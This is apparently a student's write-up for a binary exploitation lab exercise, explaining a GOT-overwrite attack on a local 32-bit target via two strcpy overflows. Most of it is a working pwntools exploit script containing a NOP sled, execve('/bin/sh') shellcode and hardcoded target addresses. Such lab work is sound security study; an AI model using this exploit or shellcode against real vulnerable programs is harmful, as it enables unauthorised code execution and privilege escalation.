## Description
Pretty straightforward-- we use the first `strcpy` overflow to control the destination of the second `strcpy`, in this case we set it to the plt got entry for the stack check fail function, and replace it with the address of our shellcode. This will make it such that when we do fail the stack check, then it will jmp to our shellcode instead of exiting. I put the shellcode in argv[1] again. 

## Exploit

```
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/pltgot/target'

payload = p32(0xffffdfae)
payload += b'a'*76
payload += p32(0x804c00c)
pad = b'\x90'*32
shellcode = asm('''
/* execve(path='/bin///sh', argv=['sh'], envp=0) */
/* push '/bin///sh\x00' */
push 0x68
push 0x732f2f2f
push 0x6e69622f
mov ebx, esp
/* push argument array ['sh\x00'] */
/* push 'sh\x00\x00' */
push 0x1010101
xor dword ptr [esp], 0x1016972
xor ecx, ecx
push ecx /* null terminate */
push 4
pop ecx
add ecx, esp
push ecx /* 'sh\x00' */
mov ecx, esp
xor edx, edx
/* call execve() */
push 0x4b /* 0xb */
pop eax
xor eax, 0x40
int 0x80
''') 
arguments = [pad + shellcode]
argv = [TARGET] + arguments

# gdb script
gdbscript = '''
init-pwndbg
b *main
c
b *0x804922e
'''

if '-d' in sys.argv: 
    p = gdb.debug(argv, env={}, gdbscript=gdbscript)
else: 
    p = process(argv, env={})

# send the payload here
p.sendline(payload)
p.interactive()
```
